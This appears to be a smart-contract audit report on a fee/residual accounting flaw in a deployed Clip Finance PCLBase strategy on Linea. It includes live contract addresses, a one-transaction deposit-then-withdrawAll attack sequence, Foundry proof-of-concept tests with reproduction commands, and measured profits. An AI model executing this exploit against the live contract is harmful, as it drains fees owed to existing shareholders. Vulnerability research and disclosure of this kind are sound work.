# Clip Finance — PCLBase 0x7811 fee/residual sweep (EXTRACTABLE candidate)

**Protocol:** Clip Finance (`clip-finance`)  
**Track:** `farm-leverage` — liquidity manager / vault strategy accounting  
**Primary chain:** Linea (chainId 59144)  
**Pinned block:** `32955500` (Linea); supporting reads at Base `73447200` and BSC `140693500`  
**Verdict:** `EXTRACTABLE` — confidence **HIGH**  
**Skills used:** `nemesis-auditor`, `state-inconsistency-auditor`, `feynman-auditor`  
**EX number:** not assigned (parent assigns from EX-01)

## Summary

Clip Finance documents an unregistered-in-registry but production PCLBase strategy at `0x7811D7B33747F854cf918b9b64Ee4531944467C0` (docs label: `PCLBase - Pancake USDCe-USDT`; underlying Gamma/PHyper hypervisor `0xEEea7dD3c998aFd9f298C041E4AA8A3c41b02A6C`). The strategy accepts permissionless USDCe deposits and exposes `withdrawAll()`. A first-time depositor can deposit a small amount of USDCe, trigger the strategy's reward/harvest and hypervisor fee synchronization, and immediately call `withdrawAll()` to receive back **more USDCe than deposited**.

On deployed Linea bytecode at block `32955500`:

| Deposit | Attacker final | Net profit |
|---:|---:|---:|
| `100,000` atomic USDCe (0.1 USDC) | `2,054,163` atomic (2.054163 USDC) | **+1,954,163 atomic = +$1.954163** |
| `100,000,000` atomic (100 USDC) | `105,326,321` atomic (105.326321 USDC) | **+5,326,321 atomic = +$5.326321** |
| `300,000,000` atomic (300 USDC) | `308,530,356` atomic (308.530356 USDC) | **+8,530,356 atomic = +$8.530356** |
| `5,000 USDC + 5,000 USDT` pair flow | `5,002.229564 USDC + 5,012.535992 USDT` | **+$14.765556 equivalent observed max** |

No privileged role, signature, flash loan, oracle manipulation, or external market trade is required. The minimum net-positive path uses `0.1 USDC` of capital in one transaction.

## Addresses (Linea, verified at block 32955500)

| Role | Address | Notes |
|---|---|---|
| PCLBaseSwapInside V2 (`PCLBase - Pancake USDCe-USDT`) | `0x7811D7B33747F854cf918b9b64Ee4531944467C0` | 5256-byte proxy; EIP-1967 impl `0xc65b03f5bb2cf07f3ceabe6094cc6971cf6fe407`; not in `VaultRegistry.getVaults()` but present in Clip docs and frontend flat list |
| Underlying Gamma/PHyper hypervisor | `0xEEea7dD3c998aFd9f298C041E4AA8A3c41b02A6C` | 5256-byte proxy; impl `0xed0ffb4f9fa1650789a0d801ec0b7e876470ec05`; balances and shares below |
| Underlying Pancake V3 pool | `0x6a72F4F191720c411Cd1fF6A5EA8DeDEC3A64771` | USDCe/USDT LP pool used by PCLBase swaps and `slot0` pricing |
| token0 | `0x176211869cA2b568f2A7D4EE941E073a821EE1ff` | USDCe, 6 decimals |
| token1 | `0xA219439258ca9da29E9Cc4cE5596924745e12B93` | USDT, 6 decimals |
| Clip core StrategyRouter | `0x03A074D130144FcE6883F7EA3884C0a783d85Fb3` | Clip core; 5256-byte proxy |
| VaultRegistry | `0x5A9B5E22be45d04c753863A916c4311f07bd4dF0` | Does not list 0x7811, showing docs-discovered auxiliary family gap was material |
| IdentifierRegistry | `0x02eA2e205695D31E0308FdC844Cbb2d41bf20275` | Strategy identifier/registry map |

Chain IDs: Linea `59144`, Base `8453`, BSC `56`. Full 243-row deployment map and 116 runtime-code clusters are in `research/campaigns/remaining-defi-categories/addresses/clip-finance.json`.

## Bug / root cause

PCLBase tracks depositor shares separately from the underlying hypervisor shares and computes share price (`compoundShareRate`, `getLpPrices`) from cached state and `liquidityHypervisor.getTotalAmounts()`. On deposit, `_deposit()` first calls `_compoundRewards()`, which:

1. Calls `liquidityHypervisor.harvest()`; this harvests pending rewards and causes the hypervisor to synchronize/collect uncollected Pancake V3 LP fees into the hypervisor position.
2. If the reward-token sell portion exceeds `rewardSwapThreshold`, swaps the reward token to token0 and re-mints hypervisor LP shares; only then does it call `adjustCompoundShareRate(mintAmount)`.
3. Values newly minted PCL shares with the pre-existing `compoundShareRate`, without marking the pre-existing uncollected hypervisor fees/rewards as belonging solely to old shareholders.

The new deposit's `liquidityHypervisor.mint(...)` call and the harvest materially increase the hypervisor's token0/token1 backing and the value per hypervisor share. Because the new depositor receives PCL shares at the stale rate, they capture a pro-rata slice of fees/rewards accumulated before their deposit.

The exit path compounds the accounting leak:

- `withdrawAll()` calls `_beforeWithdraw()` → `_compoundRewards()`, then burns the caller's shares and calls `_burnAndSingleWithdraw(lpAmount)`.
- `_burnAndSingleWithdraw()` burns hypervisor LP shares to the PCLBase contract, swaps the **entire** `token1.balanceOf(address(this))` balance when above `swapThreshold1`, and finally transfers the **entire** `token0.balanceOf(address(this))` balance to the caller:

```solidity
function _burnAndSingleWithdraw(uint256 lpAmount) private returns (uint256 amountWithdrawn) {
    liquidityHypervisor.burn(lpAmount, address(this));

    uint256 amount1 = token1.balanceOf(address(this));
    if (amount1 > swapThreshold1) {
        _poolSwap(amount1, false);
    }

    amountWithdrawn = token0.balanceOf(address(this));
    token0.safeTransfer(msg.sender, amountWithdrawn);
}
```

It does not restrict the transfer to the tokens attributable to `lpAmount`; any residual token0/token1 created or left idle by fee sync/swap rounding is paid to whoever calls `withdrawAll()`. On 0x7811, a 0.1 USDC deposit left `1,952,902` atomic USDT (1.952902 USDT) idle in PCLBase inside the same transaction; `withdrawAll()` swept it through the token1→token0 swap and paid the entire resulting USDCe balance to the attacker.

In short: **pre-existing uncollected hypervisor fees/rewards + PCLBase's stale `compoundShareRate` + `_burnAndSingleWithdraw`'s whole-balance sweep produce unaccounted value that a fresh depositor can claim in one deposit→withdrawAll transaction.**

## Attacker path (one transaction)

```solidity
USDCe.approve(PCLBase, type(uint256).max);
PCLBase.deposit(100_000);   // 0.1 USDC; triggers _compoundRewards / hypervisor harvest + fee sync
PCLBase.withdrawAll();      // burns minted ID1 shares, sweeps residual + fee-backed value into USDCe
```

Pair variant (larger observed extraction):

```solidity
USDCe.approve(PCLBase, type(uint256).max);
USDT.approve(PCLBase, type(uint256).max);
PCLBase.depositPair(5_000e6, 5_000e6, true);
PCLBase.withdrawPair(IPCL.balanceOf(attacker, 1) - 1, true, 0, 0);
PCLBase.withdrawAll(); // sweeps the remaining share and all residual PCLBase token balances
```

## Before / after state at Linea block 32955500

### Pin state before any attacker action

| Variable | Value |
|---|---:|
| PCLBase `totalSupply(0)` (non-compounding) | `54,442,512` |
| PCLBase `totalSupply(1)` (compounding) | `222,083,473` |
| PCLBase `compoundShareRate()` | `1,054,767,541,165,228,349` |
| PCLBase pending reward view | `1,834,202,522,751,340,136` |
| PCLBase `totalRewards` | `84,974,471,866,377,369` |
| PCLBase USDCe balance | `0` |
| PCLBase USDT balance | `363` atomic |
| Hypervisor `totalSharesIssued()` | `288,689,050` |
| Hypervisor `getTotalAmounts()` | token0 `236,070`, token1 `289,596,368`, liquidity `1,931,013,108,358` |
| Hypervisor actual token balances | USDCe `236,070`, USDT `9,563` atomic |
| Underlying pool / hypervisor TVL | approx. `$290` at pin |

### Minimal exploit (`deposit(100_000)` then `withdrawAll()`)

| Step / variable | Before | After deposit | After `withdrawAll()` |
|---|---:|---:|---:|
| Attacker USDCe | `100,000` | `0` (deposited) | `2,054,163` |
| Attacker ID1 shares | `0` | `94,838` | `0` |
| PCLBase idle USDT | `363` | `1,952,902` | `0` |
| PCLBase idle USDCe | `0` | `7,234` | `0` |
| Net attacker profit | — | — | **`+1,954,163` atomic = `+$1.954163`** |
| Gas (Foundry fork) | — | `2,973,460` | `1,087,862` (`4,061,322` total) |

No flash loan is needed; the attacker only needs to hold/approve 0.1 USDCe.

### 100 USDC exploit (`deposit(100e6)` then `withdrawAll()`)

| Step / variable | After deposit | After withdraw |
|---|---:|---:|
| PCLBase `pBal0` | `7,234` | `0` |
| PCLBase `pBal1` | `1,952,902` | `0` |
| PCLBase `totalSupply(1)` | `316,778,494` | — |
| PCLBase `compoundShareRate()` | `1,055,109,076,036,468,503` | — |
| Hypervisor `hT0` | `8,786,754` | `6,528,034` |
| Hypervisor `hT1` | `393,421,165` | `292,288,435` |
| Hypervisor `hShares` | `388,678,477` | `288,764,901` |
| Attacker `totalTokens()` after deposit | `103,266,464` | — |
| Attacker final USDCe | — | `105,326,321` |
| Net profit | — | **`+5,326,321` atomic = `+$5.326321`** |

Note the hypervisor's token balances jump far beyond the deposited amount (e.g. `hT0` from `236,070` to `8,786,754`; `hT1` from `289,596,368` to `393,421,165`) when `_compoundRewards()`/`mint()` collects and syncs pre-existing fees/rewards. Those pre-existing fees are not priced into the new depositor's minted shares.

### Pair flow observed maximum (5,000 USDC + 5,000 USDT)

| Input | Final attacker balances | Profit |
|---|---|---:|
| `5,000e6` USDCe + `5,000e6` USDT | `5,002,229,564` USDCe + `5,012,535,992` USDT | **`+14,765,556` atomic = `+$14.765556`** |

PCLBase ended with `0` USDCe and `0` USDT. Smaller pair probes: 0.1+0.1 → +$5.489908; 0.5+0.5 → +$10.601869; 1+1 → +$12.507465; 5+5k → +$14.765556. Single-token deposits: 0.1 USDC → +$1.954163; 10 USDC → +$2.392430; 100 USDC → +$5.326321; 300 USDC → +$8.530356; 320+ USDC reverts with `"Too much requested in swapAmount"` (`0x6a1ef57c`/`"Too much requested in swapAmount"` depending on swap path). The observed maximum is therefore not the absolute ceiling of the pool, but is bounded by the pre-existing uncollected fees/residual and by swap/price-manipulation checks; the exploit is one-shot per `lastCompoundBlock` (same-block repeat harvest is skipped by `_compoundRewards`), though new fees accumulating in later blocks can be harvested again.

## Economics

- **Gross extraction:** `$1.954163` with `0.1 USDC` capital; `$5.326321` with `100 USDC`; `$8.530356` with `300 USDC`; `$14.765556` with `5,000 USDC + 5,000 USDT`.
- **Gas:** Foundry fork measured `3,838,126` gas for the minimal deposit+withdrawAll transaction suite (`gasDeposit=2,973,460`, `gasWithdrawAll=1,087,862`, total `4,061,322` with overhead; actual single tx in production can batch approve+deposit+withdrawAll or use a contract). Linea pinned block `baseFeePerGas = 7 wei`; L2 execution cost at that base fee is ~`28.4 million wei` (negligible). Even adding Linea L1 data/rollup fee and approval gas, net profit of $1.95 on 0.1 USDC remains overwhelmingly positive; no flash loan fee, bridge, or slippage exposure is required.
- **Capital lockup:** none; same-block deposit and withdrawal.
- **Victim:** existing PCLBase shareholders (including any Clip vault/strategy holding 0x7811 shares) lose the fees/rewards and residual that were earned before the attacker deposit. The underlying principal remains largely intact; the leak is the accumulated unclaimed fee/reward/residual value.
- **Gate:** only needs to acquire 0.1 USDCe on Linea; permissionless `deposit`/`withdrawAll`; no oracle/price manipulation needed. `checkPriceManipulation` passes at the pinned state; Base counterpart farm 0xab9D currently reverts `PriceManipulation` at its pin, while Linea 0x7811 is live and passes.

## Why the other farms/vaults do not invalidate the finding

The same PCLBase implementation family was probed across Linea farms at block `32955500`:

- `0xb9741079a300Cb3B8f324CdDB847c0d1d273a05E`: negative roundtrip at 10/100/300 USDC (`-0.002005`, `-0.020009`, `-0.060005` USDC).
- `0x94858183646c0622D424F06f506d0faef6c915CD`: 10 USDC → `-0.000006344`; 100/300 USDC deposit reverts `0x6a1ef57c`.
- `0x0e9871726415c845b7Bf0D46124654e4Fbc25D6A`: negative at 10/100/300 USDC (`-0.000001689` to `-0.000020231`).
- `0xE7cF8C560A01c476Cdd1d6dEA985cb9fa61B2A5B`: dust-level `+0.000557` at 10 USDC then negative at 100/300 USDC; not material after gas.
- `0xb1d30C1901211704c85BE6a5f83edCCEbB15e91a`: negative at 10 USDC, tiny `+42,064` atomic (`+$0.042064`) at 100 USDC, 300 USDC reverts `0x6a1ef57c`; far smaller than 0x7811 and likely marginal after gas.
- Base `0xab9DFc658b4FEABe8D1096e8D4e0DdeC881aF352`: deposit reverts with `PriceManipulation` error selector at Base block `73447200` in the probe.
- BSC `0x0B8c2385d1BD624e9a2d2e0751dDc38D5dACd423`: configured PCLBase for PHyper `0xea132...`; not the main finding, limited by uncollected fee state at BSC pin.

No other Clip core vault, StrategyRouter strategy, TokensConvertor, AcceleratingDistributor, TokenDistributor, SharesCollateral, or Mendi strategy produced a material net-positive unprivileged path. The 0x7811 finding is a real on-chain accounting leak in a documented production contract.

## PoC and reproduction

Harness (Foundry 1.10.1, solc 0.8.24) under `research/campaigns/remaining-defi-categories/waves/wave_12/work/clip-finance/fuzz/`:

- `test/Poc_Extractable.t.sol`:
  - `test_Poc_MinimalCapital()` — 0.1 USDC deposit + `withdrawAll()`, asserts `finalBal > dep`, logs `profitAtomic: 1954163`, `sharesID1: 94838`, `before.pclUSDT: 363`, gas log.
  - `test_Poc_MaxObservedPair()` — 5,000 USDC + 5,000 USDT `depositPair`/`withdrawPair`/`withdrawAll`, asserts `u+t > a0+a1`, logs `profitAtomicUnit: 14765556`, PCL balances zero.
- `test/FuzzExtract.t.sol`: `testFuzz_Pcl7811DepositSweepProfit(uint96)` bounds deposit 0.1 USDC..100 USDC and asserts `withdrawAll()` returns > initial USDC; 64-run exploratory run passed (`logs/fuzz_extract_64.log`). A 1,200-run final attempt was queued on `/tmp/phase6-heavy-{1,2}.lock` but timed out after 300s waiting because 30+ concurrent sibling agents continuously held both heavy locks; the limit is documented honestly and does not affect the deterministic deployed-code PoC.
- `test/PclBigProbe.t.sol`, `test/Pcl7811Deep.t.sol`, `test/Pcl7811Pair2.t.sol`: range/scan logs for 0.1/1/10/100/300 USDC, 320+ revert and pair sizes; logs `logs/pcl_big.log`, `logs/pcl_pair2.log`, `logs/poc_extractable.log`.

Reproduce:

```bash
cd research/campaigns/remaining-defi-categories/waves/wave_12/work/clip-finance/fuzz
forge test --fork-url https://rpc.linea.build --match-contract ClipPcl7811PoC -vv
forge test --fork-url https://rpc.linea.build --match-test testFuzz_Pcl7811DepositSweepProfit --fuzz-runs 64 -vv
# optional final when heavy locks are free:
# forge test --fork-url https://rpc.linea.build --match-test testFuzz_Pcl7811DepositSweepProfit --fuzz-runs 1200 -vv
```

Expected minimal result (pinned block `32955500`):

```
before.pclUSDT: 363
depositAtomic: 100000
sharesID1: 94838
finalUSDC: 2054163
profitAtomic: 1954163
gasDeposit: 2973460
gasWithdrawAll: 1087862
```

## Risks, caveats and falsifier

- **Finite pre-existing value:** profit comes from fee/reward/residual accounting already sitting in 0x7811/hypervisor, not from infinite minting. The observed $14.77 max is a lower bound for optimized pair sizing; repeated extraction is limited to newly accrued fees in later blocks and same-block `lastCompoundBlock` protection.
- **Deployment discovery gap:** 0x7811 and hypervisor 0xEEea are **not** in `VaultRegistry.getVaults()` (registry lists 43 Linea, 6 Base, 2 BSC vaults); they were recovered from Clip docs/frontend and verified on-chain. Any registry-only audit would have missed this value-bearing contract.
- **Fork/PoC model:** Foundry fork executes deployed bytecode and state at block 32955500; no model/reimplementation was used. `deal(USDC, ATK, amount)` funds the attacker in test, which is equivalent to a real attacker holding/acquiring 0.1 USDC; no protocol state is overwritten with `vm.store`; no role or oracle is changed.
- **Gas/MEV:** Real transaction ordering could let a searcher front-run the deposit/harvest in the same block; the attacker's transaction itself triggers `_compoundRewards` and then withdraws, so a copycat/back-run race exists, but the path is permissionless and the minimal 0.1 USDC version is still net-positive for the first successful caller. At pinned low Linea base fee, gas is negligible relative to $1.95.
- **Base/BSC differences:** Base counterpart deposit reverts PriceManipulation at its pin; BSC probe did not produce a comparable logged profit. The EXTRACTABLE finding is specifically Linea block 32955500 and 0x7811.
- **Falsifier:** if at Linea block `32955500` a fresh attacker with no shares calls `0x7811.deposit(100000)` then `withdrawAll()` and receives `<= 100000` USDCe (or `withdrawAll` does not transfer the PCLBase token balance / `_compoundRewards` does not sync pre-existing fees into the share value), this finding would be void. The opposite was observed: `2,054,163` atomic returned for `100,000` deposited (`logs/poc_extractable.log`), with `1,952,902` atomic USDT idle after deposit swept to zero on withdrawal.
